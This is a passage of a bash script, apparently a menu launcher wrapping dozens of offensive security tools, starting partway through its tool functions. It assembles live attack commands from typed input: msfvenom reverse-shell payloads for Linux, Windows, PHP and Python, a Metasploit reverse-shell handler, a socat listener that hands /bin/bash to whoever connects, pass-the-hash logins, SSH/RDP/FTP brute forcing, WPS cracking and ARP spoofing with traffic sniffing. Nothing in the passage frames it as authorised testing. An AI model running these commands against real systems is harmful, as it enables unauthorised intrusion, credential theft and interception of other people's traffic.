        echo " 3 - POST fuzzing"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "URL: "; read url; run_cmd "wfuzz -w /usr/share/wordlists/dirb/common.txt $url" ;;
            2) echo -n "URL with FUZZ: "; read url; run_cmd "wfuzz -w /usr/share/seclists/Fuzzing/special-chars.txt $url" ;;
            3) echo -n "URL: "; read url; echo -n "POST data with FUZZ: "; read d; run_cmd "wfuzz -w /usr/share/wordlists/dirb/common.txt -d '$d' $url" ;;
            4) return ;;
            *) tool_wfuzz ;;
        esac
    done
}

tool_commix() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 39/100: COMMIX - Command Injection${NC}"
        echo ""
        echo " 1 - Basic test GET param"
        echo " 2 - POST injection test"
        echo " 3 - Cookie injection test"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "URL with param: "; read url; run_cmd "commix -u '$url' --batch" ;;
            2) echo -n "URL: "; read url; echo -n "POST data: "; read d; run_cmd "commix -u '$url' --data='$d' --batch" ;;
            3) echo -n "URL: "; read url; echo -n "Cookie: "; read ck; run_cmd "commix -u '$url' --cookie='$ck' --batch" ;;
            4) return ;;
            *) tool_commix ;;
        esac
    done
}

tool_wafw00f() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 43/100: WAFW00F - WAF Detector${NC}"
        echo ""
        echo " 1 - Check a website for WAF"
        echo " 2 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "wafw00f $target" ;;
            2) return ;;
            *) tool_wafw00f ;;
        esac
    done
}

tool_metasploit() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 46/100: METASPLOIT - Exploitation Framework${NC}"
        echo ""
        echo " 1 - Start Metasploit console"
        echo " 2 - Multi-handler listener"
        echo " 3 - Search exploits"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) run_cmd "msfconsole" ;;
            2)
                echo -n "LHOST your IP: "; read lh; echo -n "LPORT: "; read lp
                cat > /tmp/handler.rc << EOF
use exploit/multi/handler
set PAYLOAD generic/shell_reverse_tcp
set LHOST $lh
set LPORT $lp
set ExitOnSession false
run -j
EOF
                run_cmd "msfconsole -q -r /tmp/handler.rc"
                ;;
            3) echo -n "Search term: "; read t; run_cmd "searchsploit $t" ;;
            4) return ;;
            *) tool_metasploit ;;
        esac
    done
}

tool_msfvenom() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 47/100: MSFVENOM - Payload Generator${NC}"
        echo ""
        echo " 1 - Linux reverse shell ELF"
        echo " 2 - Windows reverse shell EXE"
        echo " 3 - PHP reverse shell"
        echo " 4 - Python reverse shell"
        echo " 5 - Back"
        echo ""
        echo -n "Choose: "
        read c
        echo -n "LHOST your IP: "; read lh
        echo -n "LPORT your port: "; read lp
        echo -n "Output filename: "; read out
        case $c in
            1) run_cmd "msfvenom -p linux/x64/shell_reverse_tcp LHOST=$lh LPORT=$lp -f elf -o $out" ;;
            2) run_cmd "msfvenom -p windows/x64/shell_reverse_tcp LHOST=$lh LPORT=$lp -f exe -o $out" ;;
            3) run_cmd "msfvenom -p php/reverse_php LHOST=$lh LPORT=$lp -o $out" ;;
            4) run_cmd "msfvenom -p python/shell_reverse_tcp LHOST=$lh LPORT=$lp -o $out" ;;
            5) return ;;
            *) tool_msfvenom ;;
        esac
    done
}

tool_searchsploit() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 48/100: SEARCHSPLOIT - Exploit Database${NC}"
        echo ""
        echo " 1 - Search for exploits"
        echo " 2 - Search with exact match"
        echo " 3 - Show full path to exploit"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Search term: "; read t; run_cmd "searchsploit $t" ;;
            2) echo -n "Exact term: "; read t; run_cmd "searchsploit -e $t" ;;
            3) echo -n "Search term: "; read t; run_cmd "searchsploit -p $t" ;;
            4) return ;;
            *) tool_searchsploit ;;
        esac
    done
}

tool_evilwinrm() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 50/100: EVIL-WINRM - Windows Remote Shell${NC}"
        echo ""
        echo " 1 - Connect with password"
        echo " 2 - Connect with hash pass-the-hash"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Target IP: "; read ip; echo -n "User: "; read u; echo -n "Password: "; read -s p; echo ""; run_cmd "evil-winrm -i $ip -u $u -p '$p'" ;;
            2) echo -n "Target IP: "; read ip; echo -n "User: "; read u; echo -n "NTLM hash: "; read h; run_cmd "evil-winrm -i $ip -u $u -H $h" ;;
            3) return ;;
            *) tool_evilwinrm ;;
        esac
    done
}

tool_chisel() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 53/100: CHISEL - Fast Tunneling${NC}"
        echo ""
        echo " 1 - Start server on your attack box"
        echo " 2 - Connect client on target"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Port to listen on: "; read p; run_cmd "chisel server -p $p --reverse" ;;
            2) echo -n "Server IP: "; read s; echo -n "Server port: "; read p; echo -n "Remote port mapping: "; read r; run_cmd "chisel client $s:$p $r" ;;
            3) return ;;
            *) tool_chisel ;;
        esac
    done
}

tool_socat() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 54/100: SOCAT - Connection Relay${NC}"
        echo ""
        echo " 1 - Listen for a connection"
        echo " 2 - Connect to a remote host"
        echo " 3 - Port forward"
        echo " 4 - Reverse shell listener"
        echo " 5 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Port: "; read p; run_cmd "socat TCP-LISTEN:$p -" ;;
            2) echo -n "Target IP: "; read ip; echo -n "Port: "; read p; run_cmd "socat - TCP:$ip:$p" ;;
            3) echo -n "Listen port: "; read lp; echo -n "Forward to IP:port: "; read fwd; run_cmd "socat TCP-LISTEN:$lp,fork TCP:$fwd" ;;
            4) echo -n "Port: "; read p; run_cmd "socat TCP-LISTEN:$p,reuseaddr,fork EXEC:/bin/bash" ;;
            5) return ;;
            *) tool_socat ;;
        esac
    done
}

tool_hydra() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 71/100: HYDRA - Brute Force${NC}"
        echo ""
        echo " 1 - SSH brute force"
        echo " 2 - FTP brute force"
        echo " 3 - HTTP POST form login"
        echo " 4 - MySQL brute force"
        echo " 5 - RDP brute force"
        echo " 6 - Custom command"
        echo " 7 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target; echo -n "User: "; read u; echo -n "Wordlist: "; read w; run_cmd "hydra -l $u -P $w ssh://$target -t 4 -V" ;;
            2) get_target; echo -n "User: "; read u; echo -n "Wordlist: "; read w; run_cmd "hydra -l $u -P $w ftp://$target -V" ;;
            3) echo -n "URL: "; read url; echo -n "POST string: "; read d; echo -n "User list: "; read ul; echo -n "Pass list: "; read pl; run_cmd "hydra -L $ul -P $pl $url http-post-form '$d' -V" ;;
            4) get_target; echo -n "User: "; read u; echo -n "Wordlist: "; read w; run_cmd "hydra -l $u -P $w mysql://$target -V" ;;
            5) get_target; echo -n "User: "; read u; echo -n "Wordlist: "; read w; run_cmd "hydra -l $u -P $w rdp://$target -V" ;;
            6) get_target; echo -n "Flags: "; read f; run_cmd "hydra $f $target -V" ;;
            7) return ;;
            *) tool_hydra ;;
        esac
    done
}

tool_hashcat() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 72/100: HASHCAT - Password Cracker${NC}"
        echo ""
        echo " 1 - Crack MD5 hash"
        echo " 2 - Crack SHA1 hash"
        echo " 3 - Crack SHA256 hash"
        echo " 4 - Crack NTLM hash Windows"
        echo " 5 - Identify hash type first"
        echo " 6 - Back"
        echo ""
        echo -n "Choose: "
        read c
        echo -n "Hash file path: "; read hf; echo -n "Wordlist: "; read wl
        case $c in
            1) run_cmd "hashcat -m 0 -a 0 $hf $wl" ;;
            2) run_cmd "hashcat -m 100 -a 0 $hf $wl" ;;
            3) run_cmd "hashcat -m 1400 -a 0 $hf $wl" ;;
            4) run_cmd "hashcat -m 1000 -a 0 $hf $wl" ;;
            5) run_cmd "hashid $hf" ;;
            6) return ;;
            *) tool_hashcat ;;
        esac
    done
}

tool_john() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 73/100: JOHN - John the Ripper${NC}"
        echo ""
        echo " 1 - Crack a hash file"
        echo " 2 - Show cracked passwords"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Hash file: "; read f; run_cmd "john $f" ;;
            2) echo -n "Hash file: "; read f; run_cmd "john --show $f" ;;
            3) return ;;
            *) tool_john ;;
        esac
    done
}

tool_cewl() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 77/100: CEWL - Make Wordlist from Website${NC}"
        echo ""
        echo " 1 - Generate wordlist from URL"
        echo " 2 - Generate with depth more pages"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; echo -n "Save as: "; read f; run_cmd "cewl $target -w $f" ;;
            2) get_target_http; echo -n "Depth (e.g. 2): "; read d; echo -n "Save as: "; read f; run_cmd "cewl $target -d $d -w $f" ;;
            3) return ;;
            *) tool_cewl ;;
        esac
    done
}

tool_crunch() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 78/100: CRUNCH - Custom Wordlist Generator${NC}"
        echo ""
        echo " 1 - Generate wordlist numbers only"
        echo " 2 - Generate wordlist letters only"
        echo " 3 - Generate with custom charset"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        echo -n "Min length: "; read min; echo -n "Max length: "; read max; echo -n "Output file: "; read f
        case $c in
            1) run_cmd "crunch $min $max 0123456789 -o $f" ;;
            2) run_cmd "crunch $min $max abcdefghijklmnopqrstuvwxyz -o $f" ;;
            3) echo -n "Charset (e.g. abc123!): "; read cs; run_cmd "crunch $min $max $cs -o $f" ;;
            4) return ;;
            *) tool_crunch ;;
        esac
    done
}

tool_aircrack() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 81/100: AIRCRACK-NG - WiFi Security${NC}"
        echo ""
        echo " 1 - Enable monitor mode"
        echo " 2 - Scan for WiFi networks"
        echo " 3 - Capture handshake"
        echo " 4 - Crack WPA handshake"
        echo " 5 - Disable monitor mode"
        echo " 6 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Interface (e.g. wlan0): "; read i; run_cmd "sudo airmon-ng start $i" ;;
            2) echo -n "Monitor interface: "; read m; run_cmd "sudo timeout 15 airodump-ng $m" ;;
            3) echo -n "Monitor: "; read m; echo -n "BSSID: "; read b; echo -n "Channel: "; read ch; echo -n "File: "; read f; run_cmd "sudo timeout 30 airodump-ng -c $ch --bssid $b -w $f $m" ;;
            4) echo -n "Capture file: "; read cap; echo -n "Wordlist: "; read wl; run_cmd "aircrack-ng -w $wl $cap" ;;
            5) echo -n "Monitor interface: "; read m; run_cmd "sudo airmon-ng stop $m" ;;
            6) return ;;
            *) tool_aircrack ;;
        esac
    done
}

tool_wifite() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 82/100: WIFITE - Auto WiFi Hacking${NC}"
        echo ""
        echo " 1 - Run wifite auto mode"
        echo " 2 - Run wifite WPA only"
        echo " 3 - Run wifite WPS only"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) run_cmd "sudo wifite" ;;
            2) run_cmd "sudo wifite -wpa" ;;
            3) run_cmd "sudo wifite -wps" ;;
            4) return ;;
            *) tool_wifite ;;
        esac
    done
}

tool_reaver() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 83/100: REAVER - WPS Attack${NC}"
        echo ""
        echo " 1 - Attack WPS on a network"
        echo " 2 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Monitor interface: "; read m; echo -n "BSSID: "; read b; run_cmd "sudo reaver -i $m -b $b -vv" ;;
            2) return ;;
            *) tool_reaver ;;
        esac
    done
}

tool_bettercap() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 86/100: BETTERCAP - MITM Framework${NC}"
        echo ""
        echo " 1 - Start bettercap interactive"
        echo " 2 - Quick ARP spoof"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) run_cmd "sudo bettercap" ;;
            2) echo -n "Target IP: "; read t; echo -n "Gateway IP: "; read g; run_cmd "sudo bettercap -eval 'set arp.spoof.targets $t; arp.spoof on; net.sniff on'" ;;
            3) return ;;
            *) tool_bettercap ;;
        esac
    done
}

tool_adb() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 92/100: ADB - Android Debug Bridge${NC}"
        echo ""
        echo " 1 - List connected devices"
        echo " 2 - Connect via TCP/IP wireless"
        echo " 3 - Open shell on device"
        echo " 4 - Pull file from device"
        echo " 5 - Push file to device"
        echo " 6 - Install APK"
        echo " 7 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) run_cmd "adb devices" ;;
            2) echo -n "Device IP: "; read ip; run_cmd "adb connect $ip" ;;
            3) run_cmd "adb shell" ;;
            4) echo -n "File on device: "; read f; echo -n "Local destination: "; read d; run_cmd "adb pull $f $d" ;;
            5) echo -n "Local file: "; read f; echo -n "Device destination: "; read d; run_cmd "adb push $f $d" ;;
            6) echo -n "APK file: "; read f; run_cmd "adb install $f" ;;
            7) return ;;
            *) tool_adb ;;
        esac
    done
}

tool_trivy() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 96/100: TRIVY - Container Scanner${NC}"
        echo ""
        echo " 1 - Scan a Docker image"
        echo " 2 - Scan a directory filesystem"
        echo " 3 - Scan a GitHub repo"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Image name (e.g. nginx:latest): "; read img; run_cmd "trivy image $img" ;;
            2) echo -n "Directory path: "; read d; run_cmd "trivy fs $d" ;;
            3) echo -n "Repo URL: "; read r; run_cmd "trivy repo $r" ;;
            4) return ;;
            *) tool_trivy ;;
        esac
    done
}

tool_steghide() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 98/100: STEGHIDE - Image Steganography${NC}"
        echo ""
        echo " 1 - Hide a file inside an image"
        echo " 2 - Extract a file from an image"
        echo " 3 - Get info about an image"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "Image file: "; read img; echo -n "File to hide: "; read f; echo -n "Password: "; read -s p; echo ""; run_cmd "steghide embed -cf $img -ef $f -p '$p'" ;;
            2) echo -n "Image file: "; read img; echo -n "Password: "; read -s p; echo ""; run_cmd "steghide extract -sf $img -p '$p'" ;;
            3) echo -n "Image file: "; read img; run_cmd "steghide info $img" ;;
            4) return ;;
            *) tool_steghide ;;
        esac
    done
}

tool_foremost() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 100/100: FOREMOST - File Carving${NC}"
        echo ""
        echo " 1 - Recover all files from image"
        echo " 2 - Recover specific file types"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        echo -n "Input file (disk image): "; read img; echo -n "Output directory: "; read out
        case $c in
            1) run_cmd "sudo foremost -i $img -o $out" ;;
            2) echo -n "Types (e.g. jpg,pdf,zip): "; read t; run_cmd "sudo foremost -t $t -i $img -o $out" ;;
            3) return ;;
            *) tool_foremost ;;
        esac
    done
}

# ==============================================================
#  LAUNCH
# ==============================================================
check_and_install_tools
main_menu
